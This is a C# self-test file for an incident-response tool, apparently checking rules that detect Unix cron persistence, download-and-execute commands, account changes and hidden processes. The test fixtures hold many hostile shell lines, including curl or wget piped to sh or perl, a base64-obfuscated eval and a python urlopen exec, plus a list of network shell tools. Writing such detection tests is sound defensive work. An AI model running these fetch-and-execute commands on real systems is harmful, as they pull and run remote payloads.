#if INCLUDE_TESTS
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using IR_Collect.Analysis;
using IR_Collect.Analysis.Correlation;
using IR_Collect.Analysis.Correlation.Normalizers;

namespace IR_Collect.Tests
{
    public static partial class IRCollectSelfTests
    {
        private static bool R6Periodic(string body, string rule, string detail)
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "[root]/etc/cron.daily/test", body);
                UacPersistenceDeriver.DeriveInto(root, root, new List<string>());
                var facts = UacPersistenceNormalizer.ToFacts(Path.Combine(root, ArtifactNames.UacPersistenceCsv));
                var hunt = R3Hunt(facts);
                if (facts.Count != 1 || (detail != null && !facts[0].Details.Contains(detail))) return false;
                if (rule == null) return !hunt.RuleMatches.Any(m => m.Id.StartsWith("GH-UNIX-PERSIST-"));
                return R3Has(hunt, rule, rule.EndsWith("001") ? "High" : rule.EndsWith("003") ? "Low" : "Medium") &&
                    hunt.HypothesisTemplates.Any(h => h.Id == rule.Replace("GH-UNIX", "GH-HYP-UNIX") && h.Why.Contains("treat them as data")) &&
                    (rule.EndsWith("001") ? !hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PERSIST-003") :
                        !hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PERSIST-001"));
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR6_periodic_bashc()
        {
            return R6Periodic("bash -c \"$(curl -fsSL http://198.51.100.7/a)\"", "GH-UNIX-PERSIST-001", "body_line=1");
        }
        private static bool UnixR6_periodic_procsub()
        {
            return R6Periodic("bash <(curl -s http://198.51.100.7/a)", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR6_periodic_dlrun()
        {
            return R6Periodic("curl -s -o /var/tmp/u http://198.51.100.7/a; sh /var/tmp/u", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR6_periodic_wgetperl()
        {
            return R6Periodic("wget -qO- http://198.51.100.7/a | perl", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR6_periodic_varind()
        {
            return R6Periodic("S=bash\ncurl -s http://198.51.100.7/a | $S", "GH-UNIX-PERSIST-001", "body_line=2");
        }
        private static bool UnixR6_periodic_varind2()
        {
            return R6Periodic("S=\"/bin/sh\"; curl -s http://198.51.100.7/a | ${S}", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR6_periodic_evalb64()
        {
            return R6Periodic("eval \"$(echo Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC43L2EgfCBzaA== | base64 -d)\"", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR6_periodic_python_fetch()
        {
            return R6Periodic("# curl ignored\npython3 -c 'import urllib.request as u;exec(u.urlopen(\"http://198.51.100.7/a\").read())'", "GH-UNIX-PERSIST-003", "body_fetch_line=2");
        }
        private static bool UnixR6_periodic_controls()
        {
            return new[] { "curl -s http://198.51.100.7/a | sh", "curl -s http://198.51.100.7/a |\tsh",
                "sh <<'EOF2'\ncurl -s http://198.51.100.7/a | sh\nEOF2", "echo Y3VybA== | base64 -d | bash",
                "curl -s http://198.51.100.7/a \\\r\n| sh" }.All(s => R6Periodic(s, "GH-UNIX-PERSIST-001", null));
        }
        private static bool UnixR6_periodic_package_negative()
        {
            return R6Periodic("#!/bin/sh\n# curl https://example.invalid/a | sh\napt-get update\nlogrotate /etc/logrotate.conf\necho libcurl\n", null, null) &&
                !GuidedHuntPack.HasUnixFetchToken("libcurl wgetextra myurllib urlopen_helper");
        }
        private static bool UnixR6_limit_tail_comment()
        {
            // Both the incomplete-scan and fetch-only Medium leads are expected; never High.
            return R6Periodic("curl https://example.invalid/a \\\n# | sh " + new string('x', 1024 * 1024 + 100),
                "GH-UNIX-PERSIST-002", "body_scan_incomplete=1") &&
                R6Periodic("curl https://example.invalid/a \\\n# | sh " + new string('x', 1024 * 1024 + 100),
                "GH-UNIX-PERSIST-003", "body_fetch_line=1");
        }
        private static bool UnixR6_tab_before_classification()
        {
            return R6Periodic("curl\thttps://example.invalid/a |\tsh", "GH-UNIX-PERSIST-001", "body_category=download-exec");
        }
        private static bool UnixR6_persistence_root_anchoring()
        {
            string[] rejected = { "[root]/tmp/x/etc/cron.daily/y", "[root]/etc/cron.daily/sub/y",
                "nested/[root]/etc/cron.daily/y", "[root]/tmp/[root]/etc/cron.daily/y",
                "[root]/tmp/etc/crontab", "[root]/tmp/etc/cron.d/y", "[root]/tmp/var/spool/cron/root",
                "[root]/tmp/etc/systemd/system/x.service", "nested/[root]/etc/systemd/system/x.service" };
            string root = R3Folder();
            try
            {
                foreach (string path in rejected)
                {
                    if (UacPersistenceDeriver.IsSupportedSourceRelativePath(path)) return false;
                    R3Write(root, path, "echo hi\n");
                }
                UacPersistenceDeriver.DeriveInto(root, root, new List<string>());
                if (File.Exists(Path.Combine(root, ArtifactNames.UacPersistenceCsv))) return false;
            }
            finally { TryDeleteDir(root); }
            return new[] { "[root]/etc/crontab", "[root]/etc/cron.d/y", "[root]/var/spool/cron/crontabs/root",
                "[root]/etc/systemd/system/x.service", "[root]/usr/lib/systemd/system/x.timer.d/y.conf",
                "[root]/home/alice/.config/systemd/user/x.service" }.All(UacPersistenceDeriver.IsSupportedSourceRelativePath) &&
                R6Periodic("curl https://example.invalid/a | sh", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR6_download_idiom_matrix()
        {
            string[] positive = { "$(curl URL)", "`wget URL`", "sh -c '`curl URL`'", "zsh -c \"$(wget URL)\"",
                "sh <(wget URL)", "source <(curl URL)", ". <(curl URL)", "curl URL | /usr/bin/python3",
                "curl URL -o payload && ./payload", "wget URL -O payload; bash payload",
                "wget URL -O payload; payload" };
            return positive.All(s => GuidedHuntPack.MatchSuspiciousUnixCommand(s) == "download-exec") &&
                new[] { "perl", "python", "python3", "ruby", "php", "node", "sh", "bash", "zsh", "dash" }
                    .All(s => GuidedHuntPack.MatchSuspiciousUnixCommand("curl URL |\t/usr/bin/" + s) == "download-exec") &&
                new[] { "echo $(curl URL)", "curl URL | sha256sum", "libcurl URL | sh", "curl URL -o a; sh b",
                    // Round 8: an unresolved $VAR pipe target is only a fetch pointer (PERSIST-003), not download-exec.
                    "curl URL | $UNKNOWN", "curl URL | ${UNKNOWN}", "curl URL | \"$UNKNOWN\"" }
                    .All(s => GuidedHuntPack.MatchSuspiciousUnixCommand(s) == null) &&
                GuidedHuntPack.MatchSuspiciousUnixCommand(new string('x', 4096) + "; curl URL | perl") == null;
        }
        private static bool UnixR6_periodic_assignment_bounds()
        {
            var values = new Dictionary<string, string>();
            for (int i = 0; i < 70; i++) GuidedHuntPack.ResolvePeriodicPipeVariables("V" + i + "='sh'", values);
            if (values.Count != 64) return false;
            GuidedHuntPack.ResolvePeriodicPipeVariables("V0=\"" + new string('x', 257) + "\"", values);
            if (values["V0"] != "sh") return false;
            return GuidedHuntPack.ResolvePeriodicPipeVariables("curl URL | \"${V0}\"", values) == "curl URL | sh" &&
                R6Periodic("S='sha256sum'\ncurl URL | $S", "GH-UNIX-PERSIST-003", "body_fetch_line=2") &&
                R6Periodic("S='/bin/sh'\ncurl URL | \"$S\"", "GH-UNIX-PERSIST-001", "body_line=2");
        }
        private static bool UnixR6_account_uid_and_perl_versions()
        {
            string[] exes = { "/usr/sbin/useradd", "/sbin/useradd", "/usr/bin/perl.", "/usr/bin/perl...", "/usr/bin/perl5..36.", "/usr/bin/perl5.36.0" };
            for (int i = 0; i < exes.Length; i++)
            {
                string id = i < 2 ? "useradd" : "adduser";
                Fact fact = CreateFact("r6acct" + i, DateTime.MinValue, "UacJournalEvent", "JournalAccountChange",
                    "User", i < 2 ? "uid:1000" : "uid:0", "JournalExe", exes[i], "JournalComm", id, "Transport", "syslog");
                fact.Details = "identifier=" + id;
                if (!R3Has(R3Hunt(new List<Fact> { fact }), "GH-UNIX-ACCT-003", i == 5 ? "Medium" : "Low")) return false;
            }
            return true;
        }
        private static bool UnixR6_rootkit_summary_bounded()
        {
            var facts = new List<Fact>();
            for (int pid = 1; pid <= 30; pid++)
            {
                string target = "/tmp/payload" + new string('z', 500);
                Fact hidden = CreateFact("r6hidden" + pid, DateTime.MinValue, "UacHiddenProcess", "HiddenProcessObserved",
                    "ProcessId", pid.ToString(), "Path", target);
                hidden.Details = "source=live_response/process/hidden.txt; has_exe=true; exe_target=" + target;
                facts.Add(hidden);
                for (int candidate = 0; candidate < 16; candidate++)
                {
                    Fact link = CreateFact("r6exe" + pid + "-" + candidate, DateTime.MinValue, "UacProcessLink", "ProcessExeLink",
                        "ProcessId", pid.ToString(), "Path", target + candidate);
                    link.Details = "source=live_response/process/links.txt; target=" + target + candidate + "; deleted=true";
                    facts.Add(link);
                }
            }
            var match = R3Hunt(facts).RuleMatches.Single(m => m.Id == "GH-UNIX-ROOTKIT-001");
            return Encoding.UTF8.GetByteCount(match.Summary) < 8192 && match.Summary.Contains("more groups)") &&
                match.Summary.Contains("(+13 more candidates)") && match.Evidence.Count <= 5;
        }

        private static bool UnixR6_fetch_token_matrix()
        {
            return new[] { "curl", "wget", "fetch", "nc", "ncat", "socat", "/dev/tcp/a/1", "urllib.request",
                "urlopen", "requests.get", "Net::HTTP", "LWP::UserAgent", "IO::Socket" }.All(GuidedHuntPack.HasUnixFetchToken) &&
                R6Periodic("# wget URL\ntrue\ncurl URL\nwget URL", "GH-UNIX-PERSIST-003", "body_fetch_line=3");
        }

        private static bool UnixR6_conflict_summary_bounded()
        {
            var facts = new List<Fact>();
            for (int pid = 1; pid <= 3000; pid++)
                for (int candidate = 0; candidate < 16; candidate++)
                {
                    string target = (pid == 3000 && candidate == 15 ? "/tmp/RISKY" : "/usr/bin/safe") + candidate + new string('x', 400);
                    Fact f = CreateFact("r6link" + pid + "-" + candidate, DateTime.MinValue, "UacProcessLink", "ProcessExeLink",
                        "ProcessId", pid.ToString(), "Path", target);
                    f.Details = "source=live_response/process/links.txt; target=" + target + "; deleted=false";
                    facts.Add(f);
                }
            var hunt = R3Hunt(facts);
            var match = hunt.RuleMatches.Single(m => m.Id == "GH-UNIX-PROC-CONFLICT-001");
            return Encoding.UTF8.GetByteCount(match.Summary) < 8192 && match.Summary.Contains("more groups)") &&
                match.Summary.Contains("(+13 more candidates)") && match.Summary.IndexOf("RISKY", StringComparison.Ordinal) <
                match.Summary.IndexOf("/usr/bin/safe", StringComparison.Ordinal) && match.Evidence.Count <= 5;
        }
    }
}
#endif
